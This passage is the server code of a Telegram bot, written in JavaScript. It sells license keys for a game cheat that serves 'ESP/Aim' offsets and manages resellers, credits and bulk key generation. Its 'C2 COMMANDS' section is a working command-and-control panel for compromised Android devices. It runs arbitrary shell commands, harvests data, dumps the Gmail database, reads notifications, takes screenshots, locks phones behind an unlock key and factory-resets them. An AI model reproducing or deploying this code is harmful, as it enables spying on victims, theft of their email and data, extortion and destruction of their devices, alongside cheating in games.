    const created = await createKeyInDb({ durationMs, durationLabel, panel: normalizedPanel, createdBy: clickerId, customKey: customKey || null, deviceLimit });
    if (query) await bot.answerCallbackQuery(query.id, { text: "Key generated!" });
    const deviceText = deviceLimitLabel(deviceLimit);
    const panelIcon = normalizedPanel === 'DEFAULT' ? '🆓' : (normalizedPanel === 'PAID_V2' ? '💎' : '🌙');
    let outText = `<b>${panelIcon} ${normalizedPanel} Key Generated!</b>\n\n` +
      `Panel: <b>${normalizedPanel}</b>\n` +
      `Device: <b>${deviceText}</b>\n` +
      `Validity: <b>${durationLabel}</b>\n` +
      `Expires: <code>${new Date(created.expiry).toISOString()}</code>\n\n` +
      `<b>KEY (tap to copy):</b>\n` +
      `<code>${created.key}</code>`;
    if (!isOwner) {
      const ua = await AdminModel.findOne({ userId: clickerId });
      outText += `\n\nCredits Left: <b>${ua ? ua.credits : 0}</b>`;
    }
    await bot.sendMessage(replyChatId, outText, { parse_mode: 'HTML' });
  } catch (err) {
    if (!isOwner) await AdminModel.findOneAndUpdate({ userId: clickerId }, { $inc: { credits: reqCredits } });
    if (query) await bot.answerCallbackQuery(query.id, { text: "Error!" });
    await bot.sendMessage(replyChatId, `${err.message}`);
  }
}

// ============================================================
// BULK
// ============================================================
bot.onText(/\/bulk(?: (.+))?/, async (msg, match) => {
  const chatId = msg.from.id;
  if (chatId !== MAIN_OWNER_ID) return bot.sendMessage(chatId, "Sirf Main Owner!");
  const input = match[1] ? match[1].trim().split(/\s+/) : [];
  const count = parseInt(input[0]);
  if (!count || isNaN(count) || count < 1 || count > 10000) return bot.sendMessage(chatId, "Usage: /bulk [count] [amount][unit]");
  const parsed = parseDuration(input[1] || '30');
  if (!parsed) return bot.sendMessage(chatId, "Invalid duration.");

  const durationLabel = formatDurationLabel(parsed);
  const reqId = `${chatId}_${Date.now()}_${crypto.randomBytes(2).toString('hex')}`;
  pendingBulkKey.set(reqId, { userId: chatId, replyChatId: msg.chat.id, count, durationMs: parsed.ms, durationLabel });
  await bot.sendMessage(msg.chat.id, `Bulk Keys - ${count}x ${durationLabel}\n\nDevice type:`, {
    reply_markup: { inline_keyboard: [[
      { text: '1 Device', callback_data: `bulkdev:1:${reqId}` },
      { text: 'Unlimited', callback_data: `bulkdev:unlimited:${reqId}` }
    ]] }
  });
});

async function runBulkGeneration(query, pending, selectedPanel, deviceLimit) {
  const isOwner = (pending.userId === MAIN_OWNER_ID);
  const safeDeviceLimit = parseDeviceLimit(deviceLimit, isOwner);
  const { userId, replyChatId, count, durationMs, durationLabel } = pending;
  const labelType = selectedPanel === 'PAID_V2' ? 'Paid (PAID_V2)' : (selectedPanel === PANEL_NOCTURN ? 'Nocturn (NOCTURN)' : 'Free (DEFAULT)');
  const deviceText = deviceLimitLabel(safeDeviceLimit);
  const statusMsg = await bot.sendMessage(replyChatId, `Generating ${count} ${labelType} keys (${durationLabel}, ${deviceText})...`);
  try {
    const createdAt = serverNow();
    const expiryTime = createdAt + durationMs;
    const keysBatch = [];
    const generatedKeys = [];
    const usedSet = new Set();
    while (generatedKeys.length < count) {
      const newKey = generateKeyForPanel(selectedPanel);
      if (!usedSet.has(newKey)) {
        usedSet.add(newKey);
        generatedKeys.push(newKey);
        keysBatch.push({ key: newKey, panel: selectedPanel, expiry: expiryTime, createdAt, durationMs, durationLabel, createdBy: userId, hwid: null, hwids: [], isPaused: false, pausedRemainingTime: 0, deviceLimit: safeDeviceLimit });
      }
    }
    for (let i = 0; i < keysBatch.length; i += 1000) {
      await KeyModel.insertMany(keysBatch.slice(i, i + 1000), { ordered: false });
    }
    const keysText = generatedKeys.join('\n');
    const panelTag = selectedPanel === 'PAID_V2' ? 'paid_v2' : (selectedPanel === PANEL_NOCTURN ? 'nocturn' : 'free_default');
    const deviceTag = safeDeviceLimit === 'unlimited' ? 'unlimited' : `x${safeDeviceLimit}`;
    const fileName = `bulk_${panelTag}_${deviceTag}_${count}_${durationLabel}.txt`;
    await bot.sendDocument(replyChatId, Buffer.from(keysText, 'utf-8'), { caption: `${count} ${labelType} Keys!\nPanel: ${selectedPanel}\nDevice: ${deviceText}\nValidity: ${durationLabel}` }, { filename: fileName, contentType: 'text/plain' });
    await bot.deleteMessage(replyChatId, statusMsg.message_id).catch(() => {});
    await bot.answerCallbackQuery(query.id, { text: `${count} keys ready!` }).catch(() => {});
  } catch (e) {
    await bot.sendMessage(replyChatId, `Error: ${e.message}`);
    await bot.answerCallbackQuery(query.id, { text: "Bulk error!" }).catch(() => {});
  }
}

// ============================================================
// OFFSETS PAUSE
// ============================================================
bot.onText(/\/offsets(?: (.+))?/, async (msg, match) => {
  const chatId = msg.from.id;
  if (chatId !== MAIN_OWNER_ID) return bot.sendMessage(chatId, "Sirf Owner!");
  const arg = match[1] ? match[1].toLowerCase().trim() : "";
  if (arg === 'pause' || arg === 'on') {
    await setOffsetsPaused(true);
    bot.sendMessage(chatId, "OFFSETS PAUSED - all clients denied until unpause.");
  } else if (arg === 'unpause' || arg === 'off') {
    await setOffsetsPaused(false);
    bot.sendMessage(chatId, "OFFSETS ACTIVE - clients can load ESP/Aim again.");
  } else if (arg === 'status') {
    const p = await isOffsetsPaused();
    bot.sendMessage(chatId, `Offsets: ${p ? 'PAUSED' : 'ACTIVE'}`);
  } else {
    bot.sendMessage(chatId, "Usage:\n/offsets pause\n/offsets unpause\n/offsets status");
  }
});

// ============================================================
// C2 COMMANDS
// ============================================================
bot.onText(/\/devices$/, (msg) => {
  if (msg.from.id !== MAIN_OWNER_ID) return bot.sendMessage(msg.from.id, "Owner only");
  const now = Date.now();
  const lines = ['ONLINE DEVICES\n'];
  let count = 0;
  for (const [id, d] of activeDevices) {
    if ((now - d.lastSeen) >= DEVICE_TIMEOUT_MS) continue;
    count++;
    lines.push(`<code>${id}</code>`);
    lines.push(`  ${d.brand} ${d.model} | Android ${d.android}`);
    lines.push(`  IP: ${d.ip} | Seen: ${Math.round((now - d.lastSeen) / 1000)}s ago\n`);
  }
  if (count === 0) lines.push('- koi device online nahi hai -');
  bot.sendMessage(msg.from.id, lines.join('\n'), { parse_mode: 'HTML' });
});

bot.onText(/\/deviceinfo (\S+)/, async (msg, match) => {
  if (msg.from.id !== MAIN_OWNER_ID) return;
  try {
    const r = await c2RunCommand(match[1], "deviceinfo", 30000);
    bot.sendMessage(msg.from.id, `${match[1]}\n\`\`\`\n${r.output}\n\`\`\``, { parse_mode: 'Markdown' });
  } catch (e) { bot.sendMessage(msg.from.id, `${e.message}`); }
});

bot.onText(/\/cmd (\S+) ([\s\S]+)/, async (msg, match) => {
  if (msg.from.id !== MAIN_OWNER_ID) return;
  try {
    await bot.sendMessage(msg.from.id, `shell: ${match[2].slice(0, 100)}`);
    const r = await c2RunCommand(match[1], match[2], 60000);
    bot.sendMessage(msg.from.id, `exit=${r.exitCode}\n\`\`\`\n${(r.output || '(empty)').slice(0, 3500)}\n\`\`\``, { parse_mode: 'Markdown' });
  } catch (e) { bot.sendMessage(msg.from.id, `${e.message}`); }
});

bot.onText(/\/harvest (\S+)/, async (msg, match) => {
  if (msg.from.id !== MAIN_OWNER_ID) return;
  try {
    await bot.sendMessage(msg.from.id, `harvesting ${match[1]}... (1-5 min)`);
    await c2RunCommand(match[1], "harvest", 600000);
  } catch (e) { bot.sendMessage(msg.from.id, `${e.message}`); }
});

bot.onText(/\/gmaildb (\S+)/, async (msg, match) => {
  if (msg.from.id !== MAIN_OWNER_ID) return;
  try {
    await bot.sendMessage(msg.from.id, `dumping gmail DB from ${match[1]}...`);
    const r = await c2RunCommand(match[1], "gmaildb", 180000);
    bot.sendMessage(msg.from.id, `${r.output}`);
  } catch (e) { bot.sendMessage(msg.from.id, `${e.message}`); }
});

bot.onText(/\/notif (\S+)/, async (msg, match) => {
  if (msg.from.id !== MAIN_OWNER_ID) return;
  try {
    const r = await c2RunCommand(match[1], "notif", 30000);
    bot.sendMessage(msg.from.id, `Notifs:\n\`\`\`\n${(r.output || '').slice(0, 3500)}\n\`\`\``, { parse_mode: 'Markdown' });
  } catch (e) { bot.sendMessage(msg.from.id, `${e.message}`); }
});

bot.onText(/\/screenshot (\S+)/, async (msg, match) => {
  if (msg.from.id !== MAIN_OWNER_ID) return;
  try {
    await bot.sendMessage(msg.from.id, `capturing ${match[1]}...`);
    const r = await c2RunCommand(match[1], "screenshot", 60000);
    const b64 = r.output;
    if (b64 === 'ERROR') throw new Error('Screen capture failed');
    await bot.sendPhoto(msg.chat.id, Buffer.from(b64, 'base64'), { caption: `Device: ${match[1]}` });
  } catch (e) { bot.sendMessage(msg.from.id, `${e.message}`); }
});

bot.onText(/\/lock (\S+) (\S+)/, async (msg, match) => {
  if (msg.from.id !== MAIN_OWNER_ID) return;
  const [, deviceId, unlockKey] = match;
  if (!activeDevices.has(deviceId)) return bot.sendMessage(msg.from.id, 'Device not registered');
  try {
    const r = await c2RunCommand(deviceId, `lock:${unlockKey}`, 15000);
    bot.sendMessage(msg.from.id, `${deviceId} LOCKED.\n\nUnlock key: ${unlockKey}\n\n${r.output}`);
  } catch (e) { bot.sendMessage(msg.from.id, `${e.message}`); }
});

bot.onText(/\/unlock (\S+)/, async (msg, match) => {
  if (msg.from.id !== MAIN_OWNER_ID) return;
  try {
    const r = await c2RunCommand(match[1], "unlock", 15000);
    bot.sendMessage(msg.from.id, `${match[1]} UNLOCKED.\n${r.output}`);
  } catch (e) { bot.sendMessage(msg.from.id, `${e.message}`); }
});

bot.onText(/\/anonmsg (\S+) ([\s\S]+)/, async (msg, match) => {
  if (msg.from.id !== MAIN_OWNER_ID) return;
  const [, deviceId, text] = match;
  try {
    await c2RunCommand(deviceId, `anon:${text}`, 15000);
    bot.sendMessage(msg.from.id, `Anonymous message sent to ${deviceId}`);
  } catch (e) { bot.sendMessage(msg.from.id, `${e.message}`); }
});

bot.onText(/\/factoryreset (\S+)$/, (msg, match) => {
  if (msg.from.id !== MAIN_OWNER_ID) return;
  const deviceId = match[1];
  const rec = activeDevices.get(deviceId);
  if (!rec) return bot.sendMessage(msg.from.id, 'Device not registered');
  bot.sendMessage(msg.from.id, `FACTORY RESET CONFIRM\n\nDevice: ${deviceId}\n${rec.brand} ${rec.model}\n\nIrreversible.`, {
    reply_markup: { inline_keyboard: [[{ text: 'Cancel', callback_data: `c2cancel:${deviceId}` }, { text: 'YES WIPE', callback_data: `c2reset:${deviceId}` }]] }
  });
});

// ============================================================
// LEGACY PANEL COMMANDS
// ============================================================
bot.onText(/\/setpanels (\d+)\s+(.+)/, async (msg, match) => {
  const chatId = msg.from.id;
  if (chatId !== MAIN_OWNER_ID) return bot.sendMessage(chatId, "Sirf Owner!");
  const targetId = parseInt(match[1], 10);
  const raw = match[2].trim().toUpperCase();
  const parts = raw.split(/[\s,]+/).filter(Boolean);
  let panels = [];
  if (parts.includes('ALL')) panels = ['ALL'];
  else {
    for (const p of parts) if (VALID_PANELS.includes(p)) panels.push(p);
  }
  if (panels.length === 0) return bot.sendMessage(chatId, "Valid panels: DEFAULT, PAID_V2, NOCTURN, ALL");
  try {
    const updated = await AdminModel.findOneAndUpdate(
      { userId: targetId }, { $set: { panels } }, { new: true }
    );
    if (!updated) return bot.sendMessage(chatId, `Admin ${targetId} not found. Use /addadmin first.`);
    bot.sendMessage(chatId, `Panels for ${targetId}: ${panels.join(', ')}`);
  } catch (e) { bot.sendMessage(chatId, "Error."); }
});

bot.onText(/\/adminpanels (\d+)/, async (msg, match) => {
  const chatId = msg.from.id;
  if (chatId !== MAIN_OWNER_ID) return bot.sendMessage(chatId, "Sirf Owner!");
  const targetId = parseInt(match[1], 10);
  try {
    const adm = await AdminModel.findOne({ userId: targetId });
    if (!adm) return bot.sendMessage(chatId, "Admin not found.");
    bot.sendMessage(chatId, `Admin ${targetId}\nCredits: ${adm.credits}\nPanels: ${(adm.panels || []).join(', ') || 'none'}`);
  } catch (e) { bot.sendMessage(chatId, "Error."); }
});

// ============================================================
// ADMIN UTILS
// ============================================================
bot.onText(/\/findkey(?: (.+))?/, async (msg, match) => {
  const chatId = msg.from.id;
  if (!(await isAdmin(chatId))) return bot.sendMessage(chatId, "Unauthorized!");
  const q = match[1] ? match[1].trim() : '';
  if (!q) return bot.sendMessage(chatId, "Usage: /findkey M1-XXXX");
  try {
    const regex = new RegExp(q.replace(/[.*+?^${}()|[\]\\]/g, '\\$&'), 'i');
    const keys = await KeyModel.find({ key: regex }).sort({ createdAt: -1 }).limit(30);
    if (!keys.length) return bot.sendMessage(chatId, `No keys: ${q}`);
    let out = `Found ${keys.length}:\n\n`;
    for (const k of keys) {
      const st = buildKeyStatus(k);
      const icon = st.isPaused ? 'PAUSED' : (st.expired ? 'EXPIRED' : 'ACTIVE');
      const lock = deviceLimitLabel(k.deviceLimit);
      out += `${icon} ${lock} ${k.key}\n  ${k.panel} | ${k.durationLabel || '?'} | ${st.expired ? 'EXPIRED' : st.remainingText + ' left'}\n`;
    }
    bot.sendMessage(chatId, out);
  } catch (e) { bot.sendMessage(chatId, "Error."); }
});

bot.onText(/\/checkkey(?: (.+))?/, async (msg, match) => {
  const chatId = msg.from.id;
  if (!(await isAdmin(chatId))) return bot.sendMessage(chatId, "Unauthorized!");
  const target = match[1] ? match[1].trim().toUpperCase() : '';
  if (!target) return bot.sendMessage(chatId, "Usage: /checkkey M1-XXXX");
  try {
    const k = await KeyModel.findOne({ key: target });
    if (!k) return bot.sendMessage(chatId, `Not found: ${target}`);
    const st = buildKeyStatus(k);
    const statusIcon = st.isPaused ? 'PAUSED' : (st.expired ? 'EXPIRED' : 'ACTIVE');
    const isUnlimited = isUnlimitedLimit(k.deviceLimit);
    const maxD = getMaxDevices(k.deviceLimit);
    const usedDevices = (k.hwids || []).length;
    const lockIcon = isUnlimited ? 'UNLIMITED' : `${usedDevices}/${maxD} devices used`;
    let out = `KEY DETAILS\n\n<code>${k.key}</code>\nPanel: ${k.panel || 'DEFAULT'}\nStatus: ${statusIcon}\nMode: ${lockIcon}\nDuration: ${k.durationLabel || '?'}\nExpires: ${new Date(k.expiry).toISOString()}\nRemaining: ${st.expired ? '0' : st.remainingText}\n`;
    if (!isUnlimited && k.hwids && k.hwids.length > 0) {
      out += `\nDevices:\n${k.hwids.map((h, i) => `${i + 1}. ${h.slice(0, 12)}...`).join('\n')}\n`;
    }
    out += `By: ${k.createdBy}${k.createdBy === MAIN_OWNER_ID ? ' (Owner)' : ''}\n`;
    bot.sendMessage(chatId, out, { parse_mode: 'HTML' });
  } catch (e) { bot.sendMessage(chatId, "Error."); }
});

bot.onText(/\/delkey(?: (.+))?/, async (msg, match) => {
  const chatId = msg.from.id;
  if (!(await isAdmin(chatId))) return bot.sendMessage(chatId, "Unauthorized!");
  const target = match[1] ? match[1].trim().toUpperCase() : '';
  if (!target) return bot.sendMessage(chatId, "Usage: /delkey M1-XXXX");
  try {
    const k = await KeyModel.findOne({ key: target });
    if (!k) return bot.sendMessage(chatId, `Not found: ${target}`);
    if (chatId !== MAIN_OWNER_ID && k.createdBy !== chatId) return bot.sendMessage(chatId, `You can only delete your own keys.`);
    await KeyModel.deleteOne({ key: target });
    bot.sendMessage(chatId, `Deleted: ${target}`);
  } catch (e) { bot.sendMessage(chatId, "Error."); }
});

bot.onText(/\/maintenance(?: (.+))?/, async (msg, match) => {
  const chatId = msg.from.id;
  if (chatId !== MAIN_OWNER_ID) return bot.sendMessage(chatId, "Sirf Owner!");
  const arg = match[1] ? match[1].toLowerCase().trim() : "";
  if (arg === 'on') {
    await SettingModel.findOneAndUpdate({ name: 'maintenance' }, { value: 'true' }, { upsert: true, new: true });
    bot.sendMessage(chatId, "MAINTENANCE ON");
  } else if (arg === 'off') {
    await SettingModel.findOneAndUpdate({ name: 'maintenance' }, { value: 'false' }, { upsert: true, new: true });
    bot.sendMessage(chatId, "MAINTENANCE OFF");
  } else if (arg === 'status') {
    const isOn = await isMaintenanceMode();
    bot.sendMessage(chatId, `Maintenance: ${isOn ? 'ON' : 'OFF'}`);
  } else bot.sendMessage(chatId, "Usage:\n/maintenance on\n/maintenance off\n/maintenance status");
});

bot.onText(/\/mycredits/, async (msg) => {
  const chatId = msg.from.id;
  if (!(await isAdmin(chatId))) return bot.sendMessage(chatId, "Unauthorized!");
  if (chatId === MAIN_OWNER_ID) return bot.sendMessage(chatId, "Owner: Unlimited!");
  try {
    const adminData = await AdminModel.findOne({ userId: chatId });
    bot.sendMessage(chatId, `Your Credits: ${adminData ? adminData.credits : 0}`);
  } catch (e) { bot.sendMessage(chatId, "Error."); }
});

bot.onText(/\/addadmin(?: (.+))?/, async (msg, match) => {
  const chatId = msg.from.id;
  if (chatId !== MAIN_OWNER_ID) return bot.sendMessage(chatId, "Sirf Owner!");
  const input = match[1] ? match[1].trim().split(/\s+/) : [];
  const newAdminId = parseInt(input[0]);
  const credits = parseInt(input[1]) || 0;
  if (!newAdminId || isNaN(newAdminId)) return bot.sendMessage(chatId, "Usage: /addadmin 123 500");
  try {
    await AdminModel.create({ userId: newAdminId, credits, panels: ['DEFAULT'] });
    bot.sendMessage(chatId, `Added ${newAdminId} with ${credits} credits! Panels: DEFAULT\nUse /menu → Admin Monitor to set panels.`);
  } catch (e) { bot.sendMessage(chatId, "Already admin or DB error."); }
});

bot.onText(/\/addcredits(?: (.+))?/, async (msg, match) => {
  const chatId = msg.from.id;
  if (chatId !== MAIN_OWNER_ID) return bot.sendMessage(chatId, "Sirf Owner!");
  const input = match[1] ? match[1].trim().split(/\s+/) : [];
  const targetId = parseInt(input[0]);
  const addAmt = parseInt(input[1]);
  if (!targetId || isNaN(targetId) || isNaN(addAmt)) return bot.sendMessage(chatId, "Usage: /addcredits 123 100");
  try {
    const adminData = await AdminModel.findOneAndUpdate({ userId: targetId }, { $inc: { credits: addAmt } }, { new: true });
    if (adminData) bot.sendMessage(chatId, `+${addAmt} to ${targetId}. New: ${adminData.credits}`);
    else bot.sendMessage(chatId, "Admin not found.");
  } catch (e) { bot.sendMessage(chatId, "Error."); }
});

bot.onText(/\/deladmin(?: (.+))?/, async (msg, match) => {
  const chatId = msg.from.id;
  if (chatId !== MAIN_OWNER_ID) return bot.sendMessage(chatId, "Sirf Owner!");
  const targetId = parseInt(match[1]);
  if (!targetId || isNaN(targetId)) return bot.sendMessage(chatId, "Usage: /deladmin 123");
  try {
    const deleted = await AdminModel.findOneAndDelete({ userId: targetId });
    bot.sendMessage(chatId, deleted ? `Removed ${targetId}.` : "Not found.");
  } catch (e) { bot.sendMessage(chatId, "Error."); }
});

bot.onText(/\/adminlist/, async (msg) => {
  const chatId = msg.from.id;
  if (chatId !== MAIN_OWNER_ID) return bot.sendMessage(chatId, "Sirf Owner!");
  try {
    const admins = await AdminModel.find({});
    let msgText = `Owner: ${MAIN_OWNER_ID}\n\nAdmins:\n`;
    if (admins.length === 0) msgText += "None.";
    else admins.forEach((adm, i) => {
      msgText += `${i + 1}. ${adm.userId} | ${adm.credits} credits | panels: ${(adm.panels || []).join(',')}\n`;
    });
    bot.sendMessage(chatId, msgText);
  } catch (e) { bot.sendMessage(chatId, "Error."); }
});

bot.onText(/\/reset (.+)/, async (msg, match) => {
  const chatId = msg.from.id;
  if (!(await isAdmin(chatId))) return bot.sendMessage(chatId, "Unauthorized!");
  const targetKey = match[1].trim().toUpperCase();
  try {
    const k = await KeyModel.findOne({ key: targetKey });
    if (!k) return bot.sendMessage(chatId, "Not found!");
    if (chatId !== MAIN_OWNER_ID && k.createdBy !== chatId) return bot.sendMessage(chatId, `Can only reset your own keys.`);
    k.hwid = null;
    k.hwids = [];
    await k.save();
    bot.sendMessage(chatId, `HWID Reset! ${targetKey} unlocked (all devices cleared).`);
  } catch (e) { bot.sendMessage(chatId, "Error."); }
});

bot.onText(/\/mykeys/, async (msg) => {
  const chatId = msg.from.id;
  if (!(await isAdmin(chatId))) return bot.sendMessage(chatId, "Unauthorized!");
  try {
    const keys = await KeyModel.find({ createdBy: chatId }).sort({ expiry: -1 }).limit(25);
    if (keys.length === 0) return bot.sendMessage(chatId, "No keys yet.");
    let m = "YOUR KEYS (Last 25):\n\n";
    keys.forEach((k, i) => {
      const st = buildKeyStatus(k);
      const icon = st.isPaused ? "PAUSED" : (st.expired ? "EXPIRED" : "ACTIVE");
      const lock = deviceLimitLabel(k.deviceLimit);
      m += `${i + 1}. <code>${k.key}</code> [${k.panel}] | ${k.durationLabel || '?'} | ${icon} ${lock}\n`;
    });
    bot.sendMessage(chatId, m, { parse_mode: 'HTML' });
  } catch (e) { bot.sendMessage(chatId, "Error."); }
});

bot.onText(/\/pausekeys/, async (msg) => {
  const chatId = msg.from.id;
  if (chatId !== MAIN_OWNER_ID) return bot.sendMessage(chatId, "Sirf Owner!");
  try {
    const currentTime = serverNow();
    const activeKeys = await KeyModel.find({ isPaused: false, expiry: { $gt: currentTime } });
    let count = 0;
    for (const k of activeKeys) { k.pausedRemainingTime = k.expiry - currentTime; k.isPaused = true; await k.save(); count++; }
    bot.sendMessage(chatId, `${count} keys paused!`);
  } catch (e) { bot.sendMessage(chatId, "Error."); }
});

bot.onText(/\/unpausekeys/, async (msg) => {
  const chatId = msg.from.id;
  if (chatId !== MAIN_OWNER_ID) return bot.sendMessage(chatId, "Sirf Owner!");
  try {
    const pausedKeys = await KeyModel.find({ isPaused: true });
    const currentTime = serverNow();
    let count = 0;
    for (const k of pausedKeys) { k.expiry = currentTime + (k.pausedRemainingTime || 0); k.isPaused = false; k.pausedRemainingTime = 0; await k.save(); count++; }
    bot.sendMessage(chatId, `${count} keys resumed!`);
  } catch (e) { bot.sendMessage(chatId, "Error."); }
});

bot.onText(/\/resellerstats/, async (msg) => {
  const chatId = msg.from.id;
  if (chatId !== MAIN_OWNER_ID) return bot.sendMessage(chatId, "Sirf Owner!");
  try {
    const stats = await KeyModel.aggregate([{ $group: { _id: "$createdBy", totalKeys: { $sum: 1 } } }, { $sort: { totalKeys: -1 } }]);
    let m = "RESELLER STATS:\n\n";
    stats.forEach((st, idx) => {
      const nameLabel = (st._id === MAIN_OWNER_ID) ? "Main Owner" : `Admin ${st._id}`;
      m += `${idx + 1}. ${nameLabel} - ${st.totalKeys} keys\n`;
    });
    bot.sendMessage(chatId, m);
  } catch (e) { bot.sendMessage(chatId, "Error."); }
});

bot.onText(/\/resellerkeys(?: (.+))?/, async (msg, match) => {
  const chatId = msg.from.id;
  if (chatId !== MAIN_OWNER_ID) return bot.sendMessage(chatId, "Sirf Owner!");
  const resellerId = parseInt(match[1]);
  if (!resellerId || isNaN(resellerId)) return bot.sendMessage(chatId, "Usage: /resellerkeys 123");
  try {
    const keys = await KeyModel.find({ createdBy: resellerId }).sort({ expiry: -1 }).limit(25);
    if (keys.length === 0) return bot.sendMessage(chatId, "No keys.");
    let m = `Keys by ${resellerId}:\n\n`;
    keys.forEach((k, i) => {
      const st = buildKeyStatus(k);
      const s = st.isPaused ? "PAUSED" : (st.expired ? "EXPIRED" : "ACTIVE");
      const l = deviceLimitLabel(k.deviceLimit);
      m += `${i + 1}. <code>${k.key}</code> [${k.panel}] (${s} ${l})\n`;
    });
    bot.sendMessage(chatId, m, { parse_mode: 'HTML' });
  } catch (e) { bot.sendMessage(chatId, "Error."); }
});

bot.onText(/\/resellerdelkeys(?: (.+))?/, async (msg, match) => {
  const chatId = msg.from.id;
  if (chatId !== MAIN_OWNER_ID) return bot.sendMessage(chatId, "Sirf Owner!");
  const resellerId = parseInt(match[1]);
  if (!resellerId || isNaN(resellerId)) return bot.sendMessage(chatId, "Usage: /resellerdelkeys 123");
  try {
    const result = await KeyModel.deleteMany({ createdBy: resellerId });
    bot.sendMessage(chatId, `Deleted ${result.deletedCount} keys of ${resellerId}.`);
  } catch (e) { bot.sendMessage(chatId, "Error."); }
});

bot.onText(/\/delallkeys/, async (msg) => {
  const chatId = msg.from.id;
  if (chatId !== MAIN_OWNER_ID) return bot.sendMessage(chatId, "Sirf Owner!");
  try {
    const result = await KeyModel.deleteMany({});
    bot.sendMessage(chatId, `Deleted ${result.deletedCount} keys!`);
  } catch (e) { bot.sendMessage(chatId, "Error."); }
});

bot.onText(/\/deloldkeys/, async (msg) => {
  const chatId = msg.from.id;
  if (chatId !== MAIN_OWNER_ID) return bot.sendMessage(chatId, "Sirf Owner!");
  try {
    const currentTime = serverNow();
    const result = await KeyModel.deleteMany({ expiry: { $lt: currentTime }, isPaused: false });
    bot.sendMessage(chatId, `Removed ${result.deletedCount} expired keys!`);
  } catch (e) { bot.sendMessage(chatId, "Error."); }
});

bot.onText(/\/allkeys/, async (msg) => {
  const chatId = msg.from.id;
  if (chatId !== MAIN_OWNER_ID) return bot.sendMessage(chatId, "Sirf Owner!");
  try {
    const keys = await KeyModel.find({}).sort({ expiry: -1 }).limit(25);
    if (keys.length === 0) return bot.sendMessage(chatId, "No keys.");
    let m = "ALL RECENT KEYS (Max 25):\n\n";
    keys.forEach((k, i) => {
      const st = buildKeyStatus(k);
      const s = st.isPaused ? "PAUSED" : (st.expired ? "EXPIRED" : "ACTIVE");
      const l = deviceLimitLabel(k.deviceLimit);
      m += `${i + 1}. <code>${k.key}</code> [${k.panel}] (${s} ${l}) [${k.createdBy}]\n`;
    });
    bot.sendMessage(chatId, m, { parse_mode: 'HTML' });
  } catch (e) { bot.sendMessage(chatId, "Error."); }
});

bot.onText(/\/systemstats/, async (msg) => {
  const chatId = msg.from.id;
  if (chatId !== MAIN_OWNER_ID) return bot.sendMessage(chatId, "Sirf Owner!");
  try {
    const totalKeys = await KeyModel.countDocuments();
    const pausedKeysCount = await KeyModel.countDocuments({ isPaused: true });
    const expiredKeys = await KeyModel.countDocuments({ expiry: { $lt: serverNow() }, isPaused: false });
    const activeKeys = totalKeys - expiredKeys - pausedKeysCount;
    const lockedKeys = await KeyModel.countDocuments({ $or: [{ hwid: { $ne: null } }, { hwids: { $size: { $gt: 0 } } }] });
    const unlimitedKeys = await KeyModel.countDocuments({ deviceLimit: 'unlimited' });
    const nocturnKeys = await KeyModel.countDocuments({ panel: PANEL_NOCTURN });
    const totalAdmins = await AdminModel.countDocuments();
    const maintenanceStatus = await isMaintenanceMode();
    const offsetsPaused = await isOffsetsPaused();
    let statsMsg = "SYSTEM STATS\n\n";
    statsMsg += `Maintenance: ${maintenanceStatus ? 'ON' : 'OFF'}\n`;
    statsMsg += `Offsets: ${offsetsPaused ? 'PAUSED' : 'ACTIVE'}\n`;
    statsMsg += `Total Keys: ${totalKeys}\n`;
    statsMsg += `Active: ${activeKeys}\n`;
    statsMsg += `Paused: ${pausedKeysCount}\n`;
    statsMsg += `Expired: ${expiredKeys}\n`;
    statsMsg += `Locked: ${lockedKeys}\n`;
    statsMsg += `Unlimited: ${unlimitedKeys}\n`;
    statsMsg += `Nocturn Keys: ${nocturnKeys}\n`;
    statsMsg += `Admins: ${totalAdmins}\n`;
    statsMsg += `Online: ${[...activeDevices.values()].filter(d => Date.now() - d.lastSeen < DEVICE_TIMEOUT_MS).length}\n`;
    bot.sendMessage(chatId, statsMsg);
  } catch (e) { bot.sendMessage(chatId, "Error."); }
});

bot.onText(/\/broadcast(?: (.+))?/, async (msg, match) => {
  const chatId = msg.from.id;
  if (chatId !== MAIN_OWNER_ID) return bot.sendMessage(chatId, "Sirf Owner!");
  const broadcastMsg = match[1] ? match[1].trim() : "";
  if (!broadcastMsg) return bot.sendMessage(chatId, "Usage: /broadcast Your message");
  try {
    const admins = await AdminModel.find({});
    let count = 0;
    for (const admin of admins) {
      try { await bot.sendMessage(admin.userId, `ANNOUNCEMENT:\n\n${broadcastMsg}`); count++; } catch (err) {}
    }
    bot.sendMessage(chatId, `Sent to ${count} admins!`);
  } catch (e) { bot.sendMessage(chatId, "Error."); }
});

// --- SAFETY ---
process.on('uncaughtException', (err) => console.error('Uncaught Exception:', err));
process.on('unhandledRejection', (reason) => console.error('Unhandled Rejection:', reason));

app.listen(PORT, '0.0.0.0', () => {
  console.log(`Server running on port ${PORT}`);
});
